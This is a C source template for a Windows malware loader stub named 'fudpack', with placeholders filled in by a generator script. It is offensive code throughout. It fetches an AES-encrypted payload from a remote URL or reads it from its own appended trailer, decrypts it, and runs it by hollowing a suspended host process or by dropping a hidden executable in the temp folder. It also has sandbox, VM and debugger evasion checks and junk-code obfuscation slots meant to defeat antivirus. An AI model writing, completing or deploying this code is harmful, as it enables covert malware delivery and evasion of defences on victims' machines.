/* ============================================================
   fudpack loader stub. {{TOKEN}} placeholders are replaced by fudpack.py.
   ============================================================ */
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <bcrypt.h>
#include <winhttp.h>

#define TRAILER_MAGIC 0x4B43564E

static volatile BYTE junkAnchor = 0;

#pragma pack(push, 1)
typedef struct { BYTE hash[32]; DWORD size; DWORD magic; } TRAILER;
#pragma pack(pop)

typedef NTSTATUS (WINAPI *pNtUnmapViewOfSection)(HANDLE, PVOID);

static const BYTE g_key[32]    = {{KEY}};
static const BYTE g_nonce[12]  = {{NONCE}};
static const BYTE g_tag[16]    = {{TAG}};
static const BYTE g_digest[32] = {{SHA}};
static const wchar_t g_url[]   = L"{{URL}}";
static const wchar_t g_host[]  = L"{{HOST}}";

static DWORD {{F_RAND}}(void)
{
    LARGE_INTEGER c;
    QueryPerformanceCounter(&c);
    return (DWORD)(c.LowPart ^ GetCurrentProcessId() ^ GetTickCount());
}

static BOOL {{F_SHA}}(const BYTE *data, DWORD len, BYTE out[32])
{
    BCRYPT_ALG_HANDLE alg = NULL;
    BCRYPT_HASH_HANDLE h = NULL;
    DWORD cb = 0, obj = 0;
    BOOL ok = FALSE;

    if (BCryptOpenAlgorithmProvider(&alg, BCRYPT_SHA256_ALGORITHM, NULL, 0) < 0) return FALSE;
    if (BCryptGetProperty(alg, BCRYPT_OBJECT_LENGTH, (PUCHAR)&obj, sizeof(obj), &cb, 0) >= 0) {
        BYTE *objbuf = (BYTE *)HeapAlloc(GetProcessHeap(), 0, obj);
        if (objbuf && BCryptCreateHash(alg, &h, objbuf, obj, NULL, 0, 0) >= 0) {
            if (BCryptHashData(h, (PUCHAR)data, len, 0) >= 0 &&
                BCryptFinishHash(h, out, 32, 0) >= 0) ok = TRUE;
            BCryptDestroyHash(h);
        }
        if (objbuf) HeapFree(GetProcessHeap(), 0, objbuf);
    }
    BCryptCloseAlgorithmProvider(alg, 0);
    return ok;
}

static BOOL {{F_AES}}(const BYTE *in, DWORD inlen, BYTE *out, DWORD outcap)
{
    BCRYPT_ALG_HANDLE alg = NULL;
    BCRYPT_KEY_HANDLE key = NULL;
    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO info;
    ULONG done = 0;
    BOOL ok = FALSE;

    if (BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, NULL, 0) < 0) return FALSE;
    if (BCryptSetProperty(alg, BCRYPT_CHAINING_MODE,
            (PUCHAR)BCRYPT_CHAIN_MODE_GCM, sizeof(BCRYPT_CHAIN_MODE_GCM), 0) < 0) {
        BCryptCloseAlgorithmProvider(alg, 0);
        return FALSE;
    }
    if (BCryptGenerateSymmetricKey(alg, &key, NULL, 0, (PUCHAR)g_key, sizeof(g_key), 0) >= 0) {
        BCRYPT_INIT_AUTH_MODE_INFO(info);
        info.pbNonce = (PUCHAR)g_nonce;
        info.cbNonce = sizeof(g_nonce);
        info.pbTag = (PUCHAR)g_tag;
        info.cbTag = sizeof(g_tag);

        if (BCryptDecrypt(key, (PUCHAR)in, inlen, &info, NULL, 0, out, outcap, &done, 0) >= 0) ok = TRUE;
        BCryptDestroyKey(key);
    }
    BCryptCloseAlgorithmProvider(alg, 0);
    return ok;
}

static BOOL {{F_READ}}(BYTE **out, DWORD *outlen)
{
    wchar_t self[MAX_PATH];
    if (!GetModuleFileNameW(NULL, self, MAX_PATH)) return FALSE;

    HANDLE f = CreateFileW(self, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (f == INVALID_HANDLE_VALUE) return FALSE;

    LARGE_INTEGER size;
    if (!GetFileSizeEx(f, &size) || size.QuadPart < 4096) { CloseHandle(f); return FALSE; }

    LARGE_INTEGER pos;
    pos.QuadPart = size.QuadPart - (LONGLONG)sizeof(TRAILER);
    SetFilePointerEx(f, pos, NULL, FILE_BEGIN);

    TRAILER t;
    DWORD got = 0;
    if (!ReadFile(f, &t, sizeof(t), &got, NULL) || got != sizeof(t)) { CloseHandle(f); return FALSE; }
    if (t.magic != TRAILER_MAGIC) { CloseHandle(f); return FALSE; }
    if (t.size == 0 || t.size > (DWORD)(size.QuadPart - sizeof(TRAILER))) { CloseHandle(f); return FALSE; }

    pos.QuadPart = size.QuadPart - (LONGLONG)sizeof(TRAILER) - (LONGLONG)t.size;
    SetFilePointerEx(f, pos, NULL, FILE_BEGIN);

    BYTE *buf = (BYTE *)HeapAlloc(GetProcessHeap(), 0, t.size);
    if (!buf) { CloseHandle(f); return FALSE; }
    if (!ReadFile(f, buf, t.size, &got, NULL) || got != t.size) {
        HeapFree(GetProcessHeap(), 0, buf);
        CloseHandle(f);
        return FALSE;
    }
    CloseHandle(f);
    *out = buf;
    *outlen = t.size;
    return TRUE;
}

static BOOL {{F_FETCH}}(BYTE **out, DWORD *outlen)
{
    BOOL ok = FALSE;
    HINTERNET s = NULL, c = NULL, r = NULL;
    BYTE *buf = NULL;
    DWORD cap = 1 << 20, len = 0;

    URL_COMPONENTS uc;
    wchar_t host[256] = {0}, path[2048] = {0};
    ZeroMemory(&uc, sizeof(uc));
    uc.dwStructSize = sizeof(uc);
    uc.lpszHostName = host; uc.dwHostNameLength = 255;
    uc.lpszUrlPath = path;  uc.dwUrlPathLength = 2047;

    if (!WinHttpCrackUrl(g_url, 0, 0, &uc)) return FALSE;

    s = WinHttpOpen(L"", WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY,
                    WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!s) goto done;
    c = WinHttpConnect(s, host, uc.nPort, 0);
    if (!c) goto done;
    r = WinHttpOpenRequest(c, L"GET", path, NULL, WINHTTP_NO_REFERER,
                           WINHTTP_DEFAULT_ACCEPT_TYPES,
                           uc.nScheme == INTERNET_SCHEME_HTTPS ? WINHTTP_FLAG_SECURE : 0);
    if (!r) goto done;
    if (!WinHttpSendRequest(r, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                            WINHTTP_NO_REQUEST_DATA, 0, 0, 0)) goto done;
    if (!WinHttpReceiveResponse(r, NULL)) goto done;

    buf = (BYTE *)HeapAlloc(GetProcessHeap(), 0, cap);
    if (!buf) goto done;

    for (;;) {
        DWORD avail = 0, read = 0;
        if (!WinHttpQueryDataAvailable(r, &avail) || avail == 0) break;
        if (len + avail > cap) {
            BYTE *nb = (BYTE *)HeapReAlloc(GetProcessHeap(), 0, buf, cap * 2);
            if (!nb) goto done;
            buf = nb; cap *= 2;
        }
        if (!WinHttpReadData(r, buf + len, avail, &read)) goto done;
        len += read;
    }
    if (len > 0) { *out = buf; *outlen = len; buf = NULL; ok = TRUE; }

done:
    if (buf) HeapFree(GetProcessHeap(), 0, buf);
    if (r) WinHttpCloseHandle(r);
    if (c) WinHttpCloseHandle(c);
    if (s) WinHttpCloseHandle(s);
    return ok;
}

/* Hollow into a signed host. g_host empty -> hollow into our own image. */
static BOOL {{F_HOLLOW}}(BYTE *pe, DWORD len)
{
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)pe;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return FALSE;

    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(pe + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return FALSE;
    if (nt->OptionalHeader.SizeOfImage > len) return FALSE;

    wchar_t target[MAX_PATH];
    if (g_host[0]) {
        lstrcpynW(target, g_host, MAX_PATH);
    } else if (!GetModuleFileNameW(NULL, target, MAX_PATH)) {
        return FALSE;
    }

    STARTUPINFOW si; ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si);
    PROCESS_INFORMATION pi; ZeroMemory(&pi, sizeof(pi));

    if (!CreateProcessW(target, target, NULL, NULL, FALSE,
                        CREATE_SUSPENDED | CREATE_NO_WINDOW, NULL, NULL, &si, &pi))
        return FALSE;

    CONTEXT ctx; ZeroMemory(&ctx, sizeof(ctx)); ctx.ContextFlags = CONTEXT_FULL;
    if (!GetThreadContext(pi.hThread, &ctx)) { TerminateProcess(pi.hProcess, 0); return FALSE; }

    PVOID imageBase = (PVOID)nt->OptionalHeader.ImageBase;
    pNtUnmapViewOfSection unmap =
        (pNtUnmapViewOfSection)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtUnmapViewOfSection");
    if (unmap) unmap(pi.hProcess, imageBase);

    PVOID base = VirtualAllocEx(pi.hProcess, imageBase, nt->OptionalHeader.SizeOfImage,
                                MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!base) base = VirtualAllocEx(pi.hProcess, NULL, nt->OptionalHeader.SizeOfImage,
                                     MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!base) { TerminateProcess(pi.hProcess, 0); return FALSE; }

    WriteProcessMemory(pi.hProcess, base, pe, nt->OptionalHeader.SizeOfHeaders, NULL);

    PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION(nt);
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (!sec[i].SizeOfRawData) continue;
        WriteProcessMemory(pi.hProcess, (BYTE *)base + sec[i].VirtualAddress,
                           pe + sec[i].PointerToRawData, sec[i].SizeOfRawData, NULL);
    }

#ifdef _WIN64
    WriteProcessMemory(pi.hProcess, (BYTE *)ctx.Rdx + 0x10, &base, sizeof(PVOID), NULL);
    ctx.Rcx = (DWORD64)((BYTE *)base + nt->OptionalHeader.AddressOfEntryPoint);
#else
    WriteProcessMemory(pi.hProcess, (BYTE *)ctx.Ebx + 0x08, &base, sizeof(PVOID), NULL);
    ctx.Eax = (DWORD)((BYTE *)base + nt->OptionalHeader.AddressOfEntryPoint);
#endif

    SetThreadContext(pi.hThread, &ctx);
    ResumeThread(pi.hThread);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return TRUE;
}

static BOOL {{F_DROP}}(BYTE *pe, DWORD len)
{
    wchar_t tmp[MAX_PATH], path[MAX_PATH];
    if (!GetTempPathW(MAX_PATH, tmp)) return FALSE;
    wsprintfW(path, L"%s%08X.exe", tmp, {{F_RAND}}());

    HANDLE f = CreateFileW(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                           FILE_ATTRIBUTE_HIDDEN, NULL);
    if (f == INVALID_HANDLE_VALUE) return FALSE;

    DWORD wrote = 0;
    WriteFile(f, pe, len, &wrote, NULL);
    CloseHandle(f);
    if (wrote != len) return FALSE;

    STARTUPINFOW si; ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si);
    PROCESS_INFORMATION pi; ZeroMemory(&pi, sizeof(pi));

    if (!CreateProcessW(path, path, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) return FALSE;

    WaitForSingleObject(pi.hProcess, INFINITE);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    DeleteFileW(path);
    return TRUE;
}

static BOOL {{F_ANTI}}(void)
{
    MEMORYSTATUSEX ms; ZeroMemory(&ms, sizeof(ms)); ms.dwLength = sizeof(ms);
    GlobalMemoryStatusEx(&ms);

    SYSTEM_INFO si; ZeroMemory(&si, sizeof(si)); GetSystemInfo(&si);

    if (GetTickCount64() < {{MIN_UPTIME}}) return FALSE;
    if (ms.ullTotalPhys < {{MIN_RAM}}) return FALSE;
    if (si.dwNumberOfProcessors < {{MIN_CPU}}) return FALSE;

    wchar_t name[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD n = MAX_COMPUTERNAME_LENGTH + 1;
    if (GetComputerNameW(name, &n)) {
        CharUpperBuffW(name, n);
        static const wchar_t *bad[] = { L"SANDBOX", L"MALTEST", L"VIRUS", L"ANALYSIS",
                                        L"WINE", L"CLOUD", L"TEST", NULL };
        for (int i = 0; bad[i]; i++) if (wcsstr(name, bad[i])) return FALSE;
    }
    return TRUE;
}

static int run(void)
{
    {{JUNK1}}
    {{JUNK2}}

#if {{ANTIDBG}}
    if (IsDebuggerPresent()) Sleep(1500);
#endif

#if {{ANTI}}
    if (!{{F_ANTI}}()) Sleep({{SLEEP}});
#endif

    {{JUNK3}}

    BYTE *{{V_BUF}} = NULL;
    DWORD {{V_LEN}} = 0;

#if {{MODE_APPEND}}
    if (!{{F_READ}}(&{{V_BUF}}, &{{V_LEN}})) return 1;
#else
    if (!{{F_FETCH}}(&{{V_BUF}}, &{{V_LEN}})) return 1;
#endif

    {{JUNK4}}

    BYTE {{V_TMP}}[32];
    if (!{{F_SHA}}({{V_BUF}}, {{V_LEN}}, {{V_TMP}})) return 2;
    if (memcmp({{V_TMP}}, g_digest, 32) != 0) return 3;

    BYTE *{{V_PE}} = (BYTE *)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, {{V_LEN}} + 4096);
    if (!{{V_PE}}) return 4;

    if (!{{F_AES}}({{V_BUF}}, {{V_LEN}}, {{V_PE}}, {{V_LEN}})) return 5;
    HeapFree(GetProcessHeap(), 0, {{V_BUF}});

#if {{TECH}}
    if (!{{F_HOLLOW}}({{V_PE}}, {{V_LEN}}))
#endif
        {{F_DROP}}({{V_PE}}, {{V_LEN}});

    return 0;
}

#ifdef STUB_CONSOLE
int main(void) { return run(); }
#else
int WINAPI WinMain(HINSTANCE a, HINSTANCE b, LPSTR c, int d)
{
    (void)a; (void)b; (void)c; (void)d;
    return run();
}
#endif
